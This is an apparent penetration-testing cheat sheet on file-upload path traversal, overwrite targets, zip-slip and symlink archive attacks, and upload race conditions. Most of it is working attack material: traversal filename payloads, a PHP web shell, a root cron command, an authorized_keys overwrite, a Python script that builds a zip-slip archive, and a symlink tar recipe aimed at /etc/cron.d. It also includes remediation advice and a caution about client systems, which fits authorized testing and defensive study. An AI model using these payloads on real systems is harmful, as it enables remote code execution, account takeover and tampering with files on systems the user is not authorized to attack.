# Path Traversal, Overwrite & Archive Attacks

Two primitives here: **control where the bytes land** (traversal in the filename or in an
archive entry) and **overwrite something the system trusts**. Either becomes RCE when the
destination is executed, loaded, or authenticates a login. Plus the **race** that lets you
use a file in the window before validation deletes it.

Legend: `‹…›` placeholder · `▸` technique · `⚑` quirk · `★` high-signal.

---

## 1. Path traversal in the filename

The server builds the save path from the client-supplied name without normalizing it.

**▸ Basic traversal.**
```
filename="../../../../var/www/html/uploads_public/shell.php"
filename="..\..\..\inetpub\wwwroot\shell.aspx"
```
**▸ Encoded, when `../` is filtered.**
```
..%2f..%2fshell.php     %2e%2e%2f%2e%2e%2fshell.php     ..%252f..%252fshell.php
..%c0%af..%c0%afshell.php      ....//....//shell.php     (nested, if one pass strips ../)
```
**▸ Absolute path.** Server joins or accepts it wholesale.
```
filename="/var/www/html/shell.php"      filename="C:\inetpub\wwwroot\shell.aspx"
```
**Find where it landed:** request likely webroots (`/uploads/`, `/`, `/static/`,
`/var/www/html`), diff before/after, or combine with a directory-listing/LFI you already
have. ⚑ Traversal into a *served + executing* dir = RCE; into a served-only dir = stored
XSS/defacement; into a config dir = overwrite (below).

---

## 2. Overwrite primitives (traversal/zip-slip → specific target)

Writing *outside* the upload dir lets you clobber files the system acts on. Highest-value
targets, and the RCE/takeover each gives:

| Target | Payload content | Impact |
|--------|-----------------|--------|
| `~/.ssh/authorized_keys` ★ | `ssh-ed25519 ‹YOUR-PUBKEY›` | SSH login as that user |
| `/etc/cron.d/x`, `/var/spool/cron/crontabs/‹user›` ★ | `* * * * * root bash -c 'id>/tmp/o'` | scheduled RCE (often root) |
| web app source / included file | `<?php system($_GET['c']); ?>` | RCE on next request |
| `.htaccess` in webroot | `AddType application/x-httpd-php .‹rce›` | re-enable execution (`04`) |
| served JS/CSS/HTML asset | `<script>…</script>` / JS | stored XSS / supply-chain to all users |
| app config (`config.php`, `.env`, `settings.py`) | attacker DB/host/secret values | logic compromise, creds |
| `/proc/self/...`, `/dev/...` | — | niche; usually just DoS |

⚑ Overwrite needs the web user to have write perms on the target and the target to be
*re-read/executed* after. Confirm the file changed (behaviour diff) before claiming impact.

---

## 3. Archive extraction attacks (zip-slip & symlink)

When the app **extracts** an uploaded `.zip/.tar/.tar.gz/.jar/.war/.apk/.rar/.7z`, the
entry *names* and *link targets* are attacker-controlled.

**▸ Zip-slip ★.** An entry name containing `../` escapes the extraction root.
```bash
# craft a zip whose member is named with traversal (python, lab):
python3 - <<'PY'
import zipfile
z=zipfile.ZipFile('zs.zip','w')
z.writestr('../../../../var/www/html/shell.php','<?php system($_GET["c"]); ?>')
z.writestr('readme.txt','x')
z.close()
PY
```
Affects tar/jar/war/cpio/apk/rar/7z too — any extractor that doesn't validate the
*resolved* output path against the root. (Snyk's Zip Slip disclosure; see `10`.)

**▸ Symlink in archive ★.** Put a **symlink** entry pointing outside the root, then a
regular entry that writes *through* it — beats extractors that only check an entry's
parent dir.
```bash
ln -s /etc/cron.d link           # entry 'link' -> /etc/cron.d  (a dir)
# add a second entry named 'link/x' whose write follows the planted symlink
tar -cvf evil.tar link link/x    # (craft so 'link' is extracted first)
```
Also use a symlink to make the app **read** a sensitive file: entry `secret -> /etc/passwd`,
then the app serves/exposes `secret`. ⚑ On some extractors the symlink variant is the
*only* way past a path-normalizing zip-slip fix (two entries, same path: symlink then file).

**▸ Nested/huge archive = DoS** — see `08` (decompression bomb).

**Remediation to cite:** canonicalize each entry's destination and assert it's inside the
root *after* resolving symlinks (e.g. compare `realpath`); refuse `..`, absolute paths,
and symlink entries.

---

## 4. Race conditions (TOCTOU)

**▸ Upload-then-delete window ★.** Many apps write the file to its live, servable path
*first*, then run async validation/AV and delete it if bad. In the window the file is
executable.
```
loop A:  POST shell.php  (repeat fast)
loop B:  GET  /uploads/shell.php?c=id   (repeat fast) → catch a 200 before deletion
```
Widen the window: make validation slow — upload a large file with the payload at the
**start** and megabytes of padding after, so your code is live while the server is still
reading/scanning the rest. Use Burp Intruder / Turbo Intruder with two parallel
pitchforks, or a short bash loop.

**▸ Predictable temp path (URL/stream upload).** The server stages the fetch to a temp
name derived from `uniqid()`/time/PID before moving or deleting it. If predictable, race
to read/execute it.
```
# PHP uniqid() is time+microsecond seeded → brute a small window of /tmp/php‹hex›
```

**▸ Same-name concurrent upload.** Two uploads to the same final name can interleave so a
validated name ends up pointing at unvalidated content (classic check-vs-use split).

---

## 5. Detection checklist

- Does the app reflect/accept `../`, `..\`, encoded traversal, or absolute paths in the
  filename, `filename*`, a JSON `name`, or an archive entry? Test each independently.
- After upload, can you locate the file *outside* the intended dir? (Request known paths,
  use an existing LFI/listing, diff.)
- For archives: does it extract server-side? Does the extracted tree contain your
  traversal/symlink entry's target?
- For races: is the file live before validation finishes? Measure with a tight GET loop.

> Overwrite and extraction attacks are destructive by nature. On client work, write to a
> **unique `‹CANARY›` path you control**, prove the escape with a harmless marker file,
> and do **not** clobber real `authorized_keys`/cron/config on shared systems to "prove"
> it — the traversal/zip-slip write landing outside the root is the finding. Clean up.
